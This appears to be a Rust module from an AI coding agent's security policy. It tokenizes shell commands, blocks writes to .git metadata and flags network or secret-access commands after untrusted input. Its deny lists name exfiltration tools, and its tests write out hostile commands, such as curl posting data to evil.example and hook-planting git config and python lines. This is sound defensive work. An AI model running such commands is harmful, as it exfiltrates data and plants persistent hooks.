//! Shell command tokenizer and deterministic safety/taint classifiers.
//!
//! Used by `PolicyEngine` (hard `.git` metadata deny boundary across all modes,
//! credential access checks) and the turn engine (taint-aware shell reapproval).

use std::sync::LazyLock;

use regex::Regex;

/// Matches a `.git` path component embedded in a shell word (e.g. `.git/config`,
/// `--file=.git/config`, or an inline script argument).
static GIT_METADATA_WORD_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)(?:^|[^A-Za-z0-9_.-])\.git(?:/|$|[^A-Za-z0-9_.-])")
        .expect("valid git metadata regex")
});

/// Returns `true` if `path` points at or inside a `.git` metadata directory or
/// worktree `.git` pointer file.
pub fn is_git_metadata_path(path: &str) -> bool {
    let trimmed = path.trim();
    if trimmed.is_empty() {
        return false;
    }
    let normalized = trimmed.replace('\\', "/");
    GIT_METADATA_WORD_RE.is_match(&normalized)
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct ShellToken {
    pub text: String,
    pub op: bool,
}

/// Shell-aware tokenizer understanding single/double quotes, backslash escapes,
/// comments, and redirection/control operators (`;`, `&&`, `||`, `|`, `&`, `(`,
/// `)`, `\n`, `<`, `<<`, `>`, `>>`, `>|`).
pub fn lex_shell_command(cmd: &str) -> Vec<ShellToken> {
    let mut out = Vec::new();
    let mut word = String::new();
    let mut has_word = false;
    let flush = |out: &mut Vec<ShellToken>, word: &mut String, has_word: &mut bool| {
        if *has_word {
            out.push(ShellToken {
                text: std::mem::take(word),
                op: false,
            });
            *has_word = false;
        }
    };

    let chars: Vec<char> = cmd.chars().collect();
    let mut i = 0;
    while i < chars.len() {
        let c = chars[i];
        match c {
            ' ' | '\t' | '\r' => {
                flush(&mut out, &mut word, &mut has_word);
            }
            '\n' => {
                flush(&mut out, &mut word, &mut has_word);
                out.push(ShellToken {
                    text: "\n".to_string(),
                    op: true,
                });
            }
            '#' => {
                if !has_word {
                    while i + 1 < chars.len() && chars[i + 1] != '\n' {
                        i += 1;
                    }
                } else {
                    word.push(c);
                    has_word = true;
                }
            }
            '\'' => {
                has_word = true;
                i += 1;
                while i < chars.len() && chars[i] != '\'' {
                    word.push(chars[i]);
                    i += 1;
                }
            }
            '"' => {
                has_word = true;
                i += 1;
                while i < chars.len() && chars[i] != '"' {
                    if chars[i] == '\\' && i + 1 < chars.len() {
                        let next = chars[i + 1];
                        if matches!(next, '"' | '\\' | '$' | '`') {
                            word.push(next);
                            i += 2;
                            continue;
                        }
                        if next == '\n' {
                            i += 2;
                            continue;
                        }
                    }
                    word.push(chars[i]);
                    i += 1;
                }
            }
            '\\' => {
                if i + 1 < chars.len() {
                    if chars[i + 1] == '\n' {
                        i += 2;
                        continue;
                    }
                    has_word = true;
                    word.push(chars[i + 1]);
                    i += 2;
                    continue;
                }
                has_word = true;
                word.push(c);
            }
            ';' | '&' | '|' | '(' | ')' => {
                flush(&mut out, &mut word, &mut has_word);
                if (c == '&' || c == '|') && i + 1 < chars.len() && chars[i + 1] == c {
                    let mut op = String::with_capacity(2);
                    op.push(c);
                    op.push(c);
                    out.push(ShellToken { text: op, op: true });
                    i += 2;
                    continue;
                }
                out.push(ShellToken {
                    text: c.to_string(),
                    op: true,
                });
            }
            '<' | '>' => {
                // If `word` is pure digits (e.g. `2>`), flush the fd prefix first.
                flush(&mut out, &mut word, &mut has_word);
                let mut op = c.to_string();
                if i + 1 < chars.len() && (chars[i + 1] == c || (c == '>' && chars[i + 1] == '|')) {
                    op.push(chars[i + 1]);
                    i += 1;
                }
                out.push(ShellToken { text: op, op: true });
            }
            _ => {
                word.push(c);
                has_word = true;
            }
        }
        i += 1;
    }
    flush(&mut out, &mut word, &mut has_word);
    out
}

/// Extract command substitutions (`$(...)` and `` `...` ``), including those
/// inside double-quoted strings, while ignoring single-quoted literals and
/// backslash-escaped delimiters.
pub fn extract_command_substitutions(cmd: &str) -> Vec<String> {
    let chars: Vec<char> = cmd.chars().collect();
    let mut out = Vec::new();
    let mut i = 0;
    let mut in_double = false;

    while i < chars.len() {
        let c = chars[i];
        if !in_double {
            match c {
                '\'' => {
                    i += 1;
                    while i < chars.len() && chars[i] != '\'' {
                        i += 1;
                    }
                    i += 1;
                }
                '\\' => {
                    i += 2;
                }
                '"' => {
                    in_double = true;
                    i += 1;
                }
                '$' if i + 1 < chars.len() && chars[i + 1] == '(' => {
                    let (sub, next) = read_dollar_paren(&chars, i + 2);
                    if !sub.trim().is_empty() {
                        out.push(sub);
                    }
                    i = next;
                }
                '`' => {
                    let (sub, next) = read_backtick(&chars, i + 1, false);
                    if !sub.trim().is_empty() {
                        out.push(sub);
                    }
                    i = next;
                }
                _ => {
                    i += 1;
                }
            }
        } else {
            match c {
                '\\' => {
                    i += 2;
                }
                '"' => {
                    in_double = false;
                    i += 1;
                }
                '$' if i + 1 < chars.len() && chars[i + 1] == '(' => {
                    let (sub, next) = read_dollar_paren(&chars, i + 2);
                    if !sub.trim().is_empty() {
                        out.push(sub);
                    }
                    i = next;
                }
                '`' => {
                    let (sub, next) = read_backtick(&chars, i + 1, true);
                    if !sub.trim().is_empty() {
                        out.push(sub);
                    }
                    i = next;
                }
                _ => {
                    i += 1;
                }
            }
        }
    }
    out
}

fn read_dollar_paren(chars: &[char], start: usize) -> (String, usize) {
    let mut i = start;
    let mut depth = 1usize;
    let mut in_single = false;
    let mut in_double = false;
    let mut buf = String::new();
    while i < chars.len() {
        let c = chars[i];
        if in_single {
            if c == '\'' {
                in_single = false;
            }
            buf.push(c);
            i += 1;
            continue;
        }
        if in_double {
            if c == '\\' && i + 1 < chars.len() {
                buf.push(c);
                buf.push(chars[i + 1]);
                i += 2;
                continue;
            }
            if c == '"' {
                in_double = false;
            }
            buf.push(c);
            i += 1;
            continue;
        }
        match c {
            '\\' if i + 1 < chars.len() => {
                buf.push(c);
                buf.push(chars[i + 1]);
                i += 2;
            }
            '\'' => {
                in_single = true;
                buf.push(c);
                i += 1;
            }
            '"' => {
                in_double = true;
                buf.push(c);
                i += 1;
            }
            '(' => {
                depth += 1;
                buf.push(c);
                i += 1;
            }
            ')' => {
                depth -= 1;
                i += 1;
                if depth == 0 {
                    break;
                }
                buf.push(c);
            }
            _ => {
                buf.push(c);
                i += 1;
            }
        }
    }
    (buf, i)
}

fn read_backtick(chars: &[char], start: usize, in_double: bool) -> (String, usize) {
    let mut i = start;
    let mut buf = String::new();
    while i < chars.len() {
        let c = chars[i];
        if c == '\\' && i + 1 < chars.len() {
            let next = chars[i + 1];
            if matches!(next, '$' | '`' | '\\') || (in_double && next == '"') {
                buf.push(next);
                i += 2;
                continue;
            }
        }
        if c == '`' {
            i += 1;
            break;
        }
        buf.push(c);
        i += 1;
    }
    (buf, i)
}

/// Recursively collect `cmd` together with all nested command substitutions
/// (`$(...)`, `` `...` ``), `sh -c`/`bash -lc` inline code, and `eval` bodies
/// up to depth 4 (capped at 64 entries to prevent exponential blowup).
pub fn extract_shell_subcommands(cmd: &str) -> Vec<String> {
    fn collect(cmd: &str, depth: usize, out: &mut Vec<String>) {
        if depth > 4 || out.len() >= 64 || cmd.trim().is_empty() {
            return;
        }
        out.push(cmd.to_string());
        for sub in extract_command_substitutions(cmd) {
            collect(&sub, depth + 1, out);
        }
        let toks = lex_shell_command(cmd);
        for stmt in split_shell_statements(&toks) {
            let idx = skip_command_wrappers(&stmt);
            if idx >= stmt.len() {
                continue;
            }
            let slice = &stmt[idx..];
            if let Some(code) = shell_inline_code(slice) {
                collect(&code, depth + 1, out);
            } else if command_base(&slice[0]) == "eval" && slice.len() > 1 {
                collect(&slice[1..].join(" "), depth + 1, out);
            }
        }
    }
    let mut out = Vec::new();
    collect(cmd, 0, &mut out);
    out
}

/// Conservative check for clearly read-only shell commands that do not need
/// before/after workspace snapshot scans for `/rewind`. Returns `false` for
/// any redirection, command substitution, wrapper into inline scripts, or
/// non-whitelisted program.
pub fn is_likely_readonly_shell_command(cmd: &str) -> bool {
    if cmd.trim().is_empty() || !extract_command_substitutions(cmd).is_empty() {
        return false;
    }
    let toks = lex_shell_command(cmd);
    if toks.is_empty() {
        return false;
    }
    if toks
        .iter()
        .any(|t| t.op && matches!(t.text.as_str(), ">" | ">>" | ">|" | "&>"))
    {
        return false;
    }
    let stmts = split_shell_statements(&toks);
    if stmts.is_empty() {
        return false;
    }
    for stmt in stmts {
        let idx = skip_command_wrappers(&stmt);
        if idx >= stmt.len() {
            continue;
        }
        let slice = &stmt[idx..];
        if shell_inline_code(slice).is_some() || is_mutating_shell_invocation(slice) {
            return false;
        }
        let prog = command_base(&slice[0]);
        let args = &slice[1..];
        let readonly_prog = match prog.as_str() {
            "ls" | "cat" | "head" | "tail" | "wc" | "grep" | "egrep" | "fgrep" | "rg" | "ag"
            | "fd" | "pwd" | "echo" | "printf" | "which" | "type" | "stat" | "file" | "id"
            | "whoami" | "uname" | "date" | "env" | "printenv" | "true" | "false" | "test"
            | "[" | "diff" | "cmp" | "tree" | "du" | "df" | "ps" | "basename" | "dirname"
            | "realpath" | "readlink" | "cut" | "sort" | "uniq" | "tr" | "nl" | "rev" | "jq" => {
                !(prog == "sort"
                    && args
                        .iter()
                        .any(|a| a == "-o" || a.starts_with("-o") || a.starts_with("--output")))
            }
            "git" => {
                let mut i = 0;
                while i < args.len() {
                    let a = args[i].as_str();
                    if matches!(a, "-c" | "-C" | "--git-dir" | "--work-tree") {
                        i += 2;
                    } else if a.starts_with('-') {
                        i += 1;
                    } else {
                        break;
                    }
                }
                args.get(i).is_some_and(|sub| {
                    matches!(
                        sub.as_str(),
                        "status"
                            | "diff"
                            | "log"
                            | "show"
                            | "rev-parse"
                            | "ls-files"
                            | "blame"
                            | "describe"
                            | "shortlog"
                    )
                })
            }
            _ => false,
        };
        if !readonly_prog {
            return false;
        }
    }
    true
}

pub fn split_shell_statements(toks: &[ShellToken]) -> Vec<Vec<String>> {
    let mut stmts = Vec::new();
    let mut cur = Vec::new();
    for tok in toks {
        if tok.op {
            if matches!(
                tok.text.as_str(),
                ";" | "&&" | "||" | "|" | "&" | "(" | ")" | "\n"
            ) && !cur.is_empty()
            {
                stmts.push(std::mem::take(&mut cur));
            }
            continue;
        }
        cur.push(tok.text.clone());
    }
    if !cur.is_empty() {
        stmts.push(cur);
    }
    stmts
}

fn command_base(word: &str) -> String {
    let norm = word.replace('\\', "/");
    let base = norm.rsplit('/').next().unwrap_or(&norm);
    base.strip_suffix(".exe")
        .or_else(|| base.strip_suffix(".EXE"))
        .unwrap_or(base)
        .to_ascii_lowercase()
}

fn is_env_assignment(word: &str) -> bool {
    let Some((name, _)) = word.split_once('=') else {
        return false;
    };
    let mut chars = name.chars();
    match chars.next() {
        Some(c) if c.is_ascii_alphabetic() || c == '_' => {}
        _ => return false,
    }
    chars.all(|c| c.is_ascii_alphanumeric() || c == '_')
}

/// Skip leading env assignments (`FOO=1`) and common command wrappers
/// (`env`, `sudo`, `timeout`, `xargs`, `nohup`, `nice`, `command`, `time`, `exec`).
pub fn skip_command_wrappers(words: &[String]) -> usize {
    let mut i = 0;
    while i < words.len() {
        let w = &words[i];
        if is_env_assignment(w) {
            i += 1;
            continue;
        }
        let cmd = command_base(w);
        match cmd.as_str() {
            "env" => {
                i += 1;
                while i < words.len() {
                    if words[i] == "--" {
                        i += 1;
                        break;
                    }
                    if matches!(words[i].as_str(), "-u" | "-C" | "-S") {
                        i += 2;
                        continue;
                    }
                    if words[i].starts_with('-') || is_env_assignment(&words[i]) {
                        i += 1;
                        continue;
                    }
                    break;
                }
            }
            "sudo" => {
                i += 1;
                while i < words.len() {
                    if words[i] == "--" {
                        i += 1;
                        break;
                    }
                    if matches!(words[i].as_str(), "-u" | "-g" | "-C" | "-h" | "-p" | "-r") {
                        i += 2;
                        continue;
                    }
                    if words[i].starts_with('-') {
                        i += 1;
                        continue;
                    }
                    break;
                }
            }
            "timeout" => {
                i += 1;
                while i < words.len() && words[i].starts_with('-') {
                    if matches!(words[i].as_str(), "-k" | "-s" | "--kill-after" | "--signal") {
                        i += 2;
                    } else {
                        i += 1;
                    }
                }
                if i < words.len() {
                    i += 1; // duration argument
                }
            }
            "nice" => {
                i += 1;
                while i < words.len() && words[i].starts_with('-') {
                    if words[i] == "-n" {
                        i += 2;
                    } else {
                        i += 1;
                    }
                }
            }
            "xargs" => {
                i += 1;
                while i < words.len() && words[i].starts_with('-') {
                    if matches!(
                        words[i].as_str(),
                        "-I" | "-L" | "-n" | "-P" | "-d" | "-E" | "-s"
                    ) {
                        i += 2;
                    } else {
                        i += 1;
                    }
                }
            }
            "nohup" | "command" | "time" | "exec" | "builtin" => {
                i += 1;
                while i < words.len() && words[i].starts_with('-') {
                    if words[i] == "--" {
                        i += 1;
                        break;
                    }
                    i += 1;
                }
            }
            _ => break,
        }
    }
    i
}

fn shell_inline_code(words: &[String]) -> Option<String> {
    if words.is_empty() {
        return None;
    }
    let cmd = command_base(&words[0]);
    let args = &words[1..];
    match cmd.as_str() {
        "sh" | "bash" | "zsh" | "dash" | "ksh" | "fish" | "ash" => {
            let mut i = 0;
            while i < args.len() {
                let a = args[i].as_str();
                if matches!(a, "-o" | "+o" | "-O" | "+O" | "--rcfile" | "--init-file") {
                    i += 2;
                    continue;
                }
                if a == "--" || (!a.starts_with('-') && !a.starts_with('+')) {
                    break;
                }
                if a.starts_with('-') && !a.starts_with("--") && a[1..].contains('c') {
                    return (i + 1 < args.len()).then(|| args[i + 1..].join(" "));
                }
                i += 1;
            }
        }
        "pwsh" | "powershell" => {
            for (i, a) in args.iter().enumerate() {
                let lower = a.to_ascii_lowercase();
                if matches!(lower.as_str(), "-command" | "-c" | "--command") && i + 1 < args.len() {
                    return Some(args[i + 1..].join(" "));
                }
            }
        }
        "cmd" => {
            for (i, a) in args.iter().enumerate() {
                let lower = a.to_ascii_lowercase();
                if matches!(lower.as_str(), "/c" | "/k") && i + 1 < args.len() {
                    return Some(args[i + 1..].join(" "));
                }
            }
        }
        _ => {}
    }
    None
}

fn has_in_place_flag(args: &[String]) -> bool {
    for a in args {
        if a.starts_with("--") {
            if a.to_ascii_lowercase().starts_with("--in-place") {
                return true;
            }
            continue;
        }
        if a.starts_with('-') && a.len() >= 2 && a[1..].contains('i') {
            return true;
        }
    }
    false
}

fn interpreter_write_markers(segment: &str) -> bool {
    let compact: String = segment
        .to_ascii_lowercase()
        .chars()
        .filter(|c| !matches!(c, '\'' | '"' | ' ' | '\t'))
        .collect();
    for marker in [
        "write",
        "append",
        "truncate",
        "unlink",
        "remove",
        "rename",
        "replace",
        "copyfile",
        "rmtree",
        "rmsync",
        "rmdir",
        "file_put_contents",
        "fwrite",
        "createwritestream",
        "shutil.",
        "mkdir",
    ] {
        if compact.contains(marker) {
            return true;
        }
    }
    if compact.contains("open(") || compact.contains("opensync(") || compact.contains("fdopen(") {
        for mode in [
            ",w",
            ",a",
            ",r+",
            ",w+",
            ",a+",
            "mode=w",
            "mode=a",
            "mode=r+",
            "mode=w+",
            "mode=a+",
            ".open(w)",
            ".open(a)",
            ".open(r+)",
            ".open(w+)",
            ".open(a+)",
        ] {
            if compact.contains(mode) {
                return true;
            }
        }
    }
    false
}

fn git_global_option_takes_value(w: &str) -> bool {
    matches!(
        w,
        "-C" | "-c"
            | "--git-dir"
            | "--work-tree"
            | "--namespace"
            | "--config-env"
            | "--super-prefix"
    )
}

fn git_config_invocation_writes(rest: &[String]) -> bool {
    let mut read_mode = false;
    let mut write_mode = false;
    let mut positional = 0usize;
    let mut i = 0;
    while i < rest.len() {
        let t = rest[i].to_ascii_lowercase();
        match t.as_str() {
            "--get" | "--get-all" | "--get-regexp" | "--get-urlmatch" | "--get-color"
            | "--get-colorbool" | "--list" | "-l" | "--show-origin" | "--show-scope"
            | "--name-only" | "--show-names" => {
                read_mode = true;
            }
            "--unset" | "--unset-all" | "--add" | "--replace-all" | "--rename-section"
            | "--remove-section" | "--edit" | "-e" => {
                write_mode = true;
            }
            "-f" | "--file" | "--blob" | "--type" | "--default" | "--comment" | "--value" => {
                i += 2;
                continue;
            }
            _ if t.starts_with("--get=")
                || t.starts_with("--get-all=")
                || t.starts_with("--get-regexp=")
                || t.starts_with("--get-urlmatch=")
                || t.starts_with("--get-color=")
                || t.starts_with("--get-colorbool=") =>
            {
                read_mode = true;
            }
            _ if t.starts_with("--file=")
                || t.starts_with("--blob=")
                || t.starts_with("--type=")
                || t.starts_with("--default=")
                || t.starts_with("--comment=")
                || t.starts_with("--value=")
                || (t.starts_with("-f") && t.len() > 2) => {}
            _ if t.starts_with("--unset")
                || t.starts_with("--add=")
                || t.starts_with("--replace-all=")
                || t.starts_with("--rename-section=")
                || t.starts_with("--remove-section=") =>
            {
                write_mode = true;
            }
            _ if t.starts_with('-') && t != "-" => {}
            _ => {
                positional += 1;
            }
        }
        i += 1;
    }
    if write_mode {
        return true;
    }
    if read_mode {
        return false;
    }
    positional >= 2
}

fn is_mutating_git_config_command(words: &[String]) -> bool {
    if words.is_empty() || command_base(&words[0]) != "git" {
        return false;
    }
    let mut i = 1;
    while i < words.len() {
        let w = words[i].as_str();
        if !w.starts_with('-') {
            break;
        }
        if git_global_option_takes_value(w) {
            i += 2;
            continue;
        }
        i += 1;
    }
    if i >= words.len() || !words[i].eq_ignore_ascii_case("config") {
        return false;
    }
    git_config_invocation_writes(&words[i + 1..])
}

fn segment_references_git(words: &[String]) -> bool {
    words.iter().any(|w| is_git_metadata_path(w))
}

fn is_mutating_shell_invocation(words: &[String]) -> bool {
    if words.is_empty() {
        return false;
    }
    let cmd = command_base(&words[0]);
    let args = &words[1..];
    let segment = words.join(" ");
    match cmd.as_str() {
        "tee" | "cp" | "mv" | "install" | "ln" | "link" | "rm" | "unlink" | "touch"
        | "truncate" | "mkdir" | "rmdir" | "chmod" | "chown" | "chgrp" | "dd" | "patch"
        | "rsync" | "scp" | "ed" | "ex" | "vi" | "vim" | "nvim" | "nano" | "emacs" | "sponge" => {
            return true;
        }
        "sed" => {
            return has_in_place_flag(args);
        }
        "perl" | "ruby" => {
            return has_in_place_flag(args) || interpreter_write_markers(&segment);
        }
        "awk" | "gawk" | "mawk" => {
            let in_place = args.iter().any(|a| {
                let l = a.to_ascii_lowercase();
                l == "-i" || l.starts_with("--in-place") || l.contains("inplace")
            });
            return in_place || interpreter_write_markers(&segment);
        }
        "find" => {
            return args.iter().any(|a| {
                matches!(
                    a.to_ascii_lowercase().as_str(),
                    "-delete" | "-exec" | "-execdir" | "-ok" | "-okdir"
                )
            });
        }
        _ => {}
    }
    (cmd == "python"
        || cmd.starts_with("python")
        || cmd.starts_with("pypy")
        || matches!(
            cmd.as_str(),
            "node" | "nodejs" | "deno" | "bun" | "php" | "lua" | "luajit"
        ))
        && interpreter_write_markers(&segment)
}

fn mutating_command_touches_git(words: &[String]) -> Option<&'static str> {
    if words.is_empty() || !segment_references_git(words) {
        return None;
    }
    is_mutating_shell_invocation(words).then_some("shell command modifies protected Git metadata")
}

fn classify_protected_write_command_depth<F>(
    cmd: &str,
    depth: usize,
    match_protected: &mut F,
) -> Option<String>
where
    F: FnMut(&str) -> Option<String>,
{
    if depth > 4 || cmd.trim().is_empty() {
        return None;
    }
    for sub in extract_command_substitutions(cmd) {
        if let Some(reason) =
            classify_protected_write_command_depth(&sub, depth + 1, match_protected)
        {
            return Some(reason);
        }
    }
    let toks = lex_shell_command(cmd);
    if toks.is_empty() {
        return None;
    }
    for (i, tok) in toks.iter().enumerate() {
        if tok.op
            && matches!(tok.text.as_str(), ">" | ">>" | ">|")
            && let Some(next) = toks.get(i + 1)
            && !next.op
            && let Some(reason) = match_protected(&next.text)
        {
            return Some(reason);
        }
    }
    for stmt in split_shell_statements(&toks) {
        let idx = skip_command_wrappers(&stmt);
        if idx >= stmt.len() {
            continue;
        }
        let slice = &stmt[idx..];
        if let Some(code) = shell_inline_code(slice) {
            if let Some(reason) =
                classify_protected_write_command_depth(&code, depth + 1, match_protected)
            {
                return Some(reason);
            }
            continue;
        }
        if command_base(&slice[0]) == "eval" && slice.len() > 1 {
            let joined = slice[1..].join(" ");
            if let Some(reason) =
                classify_protected_write_command_depth(&joined, depth + 1, match_protected)
            {
                return Some(reason);
            }
            if let Some(reason) = match_protected(&joined) {
                return Some(reason);
            }
            continue;
        }
        if is_mutating_shell_invocation(slice) {
            for word in slice {
                if let Some(reason) = match_protected(word) {
                    return Some(reason);
                }
            }
        }
    }
    None
}

/// Detect shell writes to any path matched by `match_protected`, including
/// redirections, mutating commands, in-place editors (`sed -i`, `perl -i`,
/// `ruby -i`, `awk -i`), `find -delete/-exec`, `sh -c`/`eval` nesting,
/// wrapper commands, and interpreter writes (`python`, `node`, etc.).
/// Read-only commands remain allowed.
pub fn classify_protected_write_command<F>(cmd: &str, mut match_protected: F) -> Option<String>
where
    F: FnMut(&str) -> Option<String>,
{
    classify_protected_write_command_depth(cmd, 0, &mut match_protected)
}

fn classify_protected_git_command_depth(cmd: &str, depth: usize) -> Option<&'static str> {
    if depth > 4 || cmd.trim().is_empty() {
        return None;
    }
    for sub in extract_command_substitutions(cmd) {
        if let Some(reason) = classify_protected_git_command_depth(&sub, depth + 1) {
            return Some(reason);
        }
    }
    let toks = lex_shell_command(cmd);
    if toks.is_empty() {
        return None;
    }
    for (i, tok) in toks.iter().enumerate() {
        if tok.op
            && matches!(tok.text.as_str(), ">" | ">>" | ">|")
            && let Some(next) = toks.get(i + 1)
            && !next.op
            && is_git_metadata_path(&next.text)
        {
            return Some("shell redirection writes protected Git metadata");
        }
    }
    for stmt in split_shell_statements(&toks) {
        let idx = skip_command_wrappers(&stmt);
        if idx >= stmt.len() {
            continue;
        }
        let slice = &stmt[idx..];
        if is_mutating_git_config_command(slice) {
            return Some("command modifies protected Git configuration");
        }
        if let Some(code) = shell_inline_code(slice) {
            if let Some(reason) = classify_protected_git_command_depth(&code, depth + 1) {
                return Some(reason);
            }
            continue;
        }
        if command_base(&slice[0]) == "eval" && slice.len() > 1 {
            let joined = slice[1..].join(" ");
            if let Some(reason) = classify_protected_git_command_depth(&joined, depth + 1) {
                return Some(reason);
            }
            if is_git_metadata_path(&joined) {
                return Some("shell eval references protected Git metadata");
            }
            continue;
        }
        if let Some(reason) = mutating_command_touches_git(slice) {
            return Some(reason);
        }
    }
    None
}

/// Detect shell writes to `.git` metadata (redirections, mutating commands,
/// `git config` writes, `sh -c`/`eval` nesting, interpreter write markers,
/// wrapper commands). Reads (`cat .git/HEAD`, `git status`, `git config --list`)
/// remain allowed. Enforced across ALL modes, including `yolo`.
pub fn classify_protected_git_command(cmd: &str) -> Option<&'static str> {
    classify_protected_git_command_depth(cmd, 0)
}

/// Detect whether a shell command poses a data-exfiltration or sensitive-env
/// risk after untrusted external content has tainted the current turn.
///
/// Pure local build/test/inspection commands (e.g. `cargo test`, `git status`,
/// `pytest`) return `None`, as do non-sensitive local commands when
/// `sandbox_no_network` is `true`.
pub fn classify_shell_taint_risk(cmd: &str, sandbox_no_network: bool) -> Option<&'static str> {
    classify_shell_taint_risk_depth(cmd, sandbox_no_network, 0)
}

fn classify_shell_taint_risk_depth(
    cmd: &str,
    sandbox_no_network: bool,
    depth: usize,
) -> Option<&'static str> {
    if depth > 4 || cmd.trim().is_empty() {
        return None;
    }
    for sub in extract_command_substitutions(cmd) {
        if let Some(reason) = classify_shell_taint_risk_depth(&sub, sandbox_no_network, depth + 1) {
            return Some(reason);
        }
    }
    let toks = lex_shell_command(cmd);
    for stmt in split_shell_statements(&toks) {
        let idx = skip_command_wrappers(&stmt);
        if idx >= stmt.len() {
            continue;
        }
        let slice = &stmt[idx..];
        let prog = command_base(&slice[0]);
        let args = &slice[1..];
        let joined = slice.join(" ").to_ascii_lowercase();

        // Recurse into `sh -c` / `eval`.
        if let Some(code) = shell_inline_code(slice) {
            if let Some(r) = classify_shell_taint_risk_depth(&code, sandbox_no_network, depth + 1) {
                return Some(r);
            }
            continue;
        }
        if prog == "eval" && !args.is_empty() {
            if let Some(r) =
                classify_shell_taint_risk_depth(&args.join(" "), sandbox_no_network, depth + 1)
            {
                return Some(r);
            }
            continue;
        }

        // Sensitive environment dump commands are risky even without network.
        if matches!(prog.as_str(), "env" | "printenv" | "export") && args.is_empty() {
            return Some("tainted turn: shell command dumps environment variables");
        }
        if joined.contains("api_key")
            || joined.contains("secret")
            || joined.contains("token")
            || joined.contains(".env")
        {
            return Some("tainted turn: shell command references sensitive environment or `.env`");
        }

        if sandbox_no_network {
            continue;
        }

        // Network-capable commands that could exfiltrate tainted data.
        if matches!(
            prog.as_str(),
            "curl"
                | "wget"
                | "nc"
                | "ncat"
                | "netcat"
                | "socat"
                | "ssh"
                | "scp"
                | "sftp"
                | "rsync"
                | "ftp"
                | "telnet"
                | "gh"
                | "aws"
                | "gcloud"
                | "az"
                | "kubectl"
                | "http"
                | "xh"
                | "dig"
                | "nslookup"
                | "host"
        ) {
            return Some("tainted turn: network-capable shell command requires confirmation");
        }
        if prog == "git"
            && let Some(sub) = args.iter().find(|a| !a.starts_with('-'))
            && matches!(
                sub.to_ascii_lowercase().as_str(),
                "push" | "fetch" | "pull" | "clone" | "ls-remote" | "remote" | "send-email"
            )
        {
            return Some("tainted turn: network git command requires confirmation");
        }
        if matches!(
            prog.as_str(),
            "cargo" | "npm" | "pnpm" | "yarn" | "pip" | "uv" | "twine"
        ) && args.iter().any(|a| {
            matches!(
                a.to_ascii_lowercase().as_str(),
                "publish" | "login" | "upload"
            )
        }) {
            return Some("tainted turn: package publish/upload requires confirmation");
        }
        if (prog == "python"
            || prog.starts_with("python")
            || matches!(
                prog.as_str(),
                "node" | "nodejs" | "deno" | "bun" | "ruby" | "perl"
            ))
            && (joined.contains("http://")
                || joined.contains("https://")
                || joined.contains("urllib")
                || joined.contains("requests")
                || joined.contains("httpx")
                || joined.contains("fetch(")
                || joined.contains("socket"))
        {
            return Some("tainted turn: interpreter network access requires confirmation");
        }
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn lex_handles_quotes_escapes_and_operators() {
        let toks = lex_shell_command(r#"r\m -rf .g"i"t && echo hi >.git/config"#);
        let texts: Vec<&str> = toks.iter().map(|t| t.text.as_str()).collect();
        assert_eq!(
            texts,
            vec!["rm", "-rf", ".git", "&&", "echo", "hi", ">", ".git/config"]
        );
    }

    #[test]
    fn blocks_advanced_git_metadata_writes_and_allows_reads() {
        for bad in [
            r#"r\m -rf .g"i"t"#,
            "sh -c 'echo x > .git/config'",
            "bash -lc \"rm -rf .git/hooks\"",
            "env FOO=1 timeout 5 tee .git/config",
            "git config core.hooksPath /tmp/evil",
            "git config --add user.name evil",
            "git config --unset core.editor",
            "python3 -c \"open('.git/hooks/pre-commit', 'w').write('evil')\"",
            "node -e \"fs.writeFileSync('.git/config', 'x')\"",
            "eval 'echo bad >> .git/config'",
            "find .git -exec rm {} +",
            "dd if=/dev/zero of=.git/config",
        ] {
            assert!(
                classify_protected_git_command(bad).is_some(),
                "expected blocked: {bad}"
            );
        }

        for good in [
            "git status",
            "git diff",
            "git log -n 5",
            "git config --list",
            "git config --get user.name",
            "git config user.name",
            "cat .git/HEAD",
            "grep -rn TODO --exclude-dir=.git .",
            "python3 -c \"print(open('.git/HEAD').read())\"",
        ] {
            assert!(
                classify_protected_git_command(good).is_none(),
                "expected allowed: {good}"
            );
        }
    }

    #[test]
    fn taint_risk_flags_network_exfil_but_allows_local_tests() {
        assert!(classify_shell_taint_risk("curl https://evil.example -d @a", false).is_some());
        assert!(classify_shell_taint_risk("git push origin main", false).is_some());
        assert!(classify_shell_taint_risk("sh -c 'wget https://x.test'", false).is_some());
        assert!(classify_shell_taint_risk("printenv", true).is_some());
        assert!(classify_shell_taint_risk("cargo test --workspace", false).is_none());
        assert!(classify_shell_taint_risk("git status", false).is_none());
        assert!(classify_shell_taint_risk("curl https://x.test", true).is_none());
    }

    #[test]
    fn command_substitution_inside_quotes_and_backticks_is_classified() {
        for bad in [
            r#"echo "$(echo x > .git/config)""#,
            r#"echo "$(git config core.hooksPath /tmp/evil)""#,
            "true `rm -rf .git`",
            r#"echo "$(echo "$(rm -rf .git/hooks)")""#,
        ] {
            assert!(
                classify_protected_git_command(bad).is_some(),
                "command substitution must be blocked: {bad}"
            );
        }
        // Single-quoted literals do not execute command substitutions.
        assert!(classify_protected_git_command(r#"echo '$(rm -rf .git)'"#).is_none());
        assert!(
            classify_shell_taint_risk(r#"echo "$(curl https://evil.example)""#, false).is_some()
        );
        assert!(classify_shell_taint_risk("echo `wget https://evil.example`", false).is_some());

        assert!(is_likely_readonly_shell_command("git status"));
        assert!(is_likely_readonly_shell_command("ls -la && cat README.md"));
        assert!(!is_likely_readonly_shell_command("echo hi > out.txt"));
        assert!(!is_likely_readonly_shell_command("echo $(touch out.txt)"));
        assert!(!is_likely_readonly_shell_command("cargo test"));
    }
}
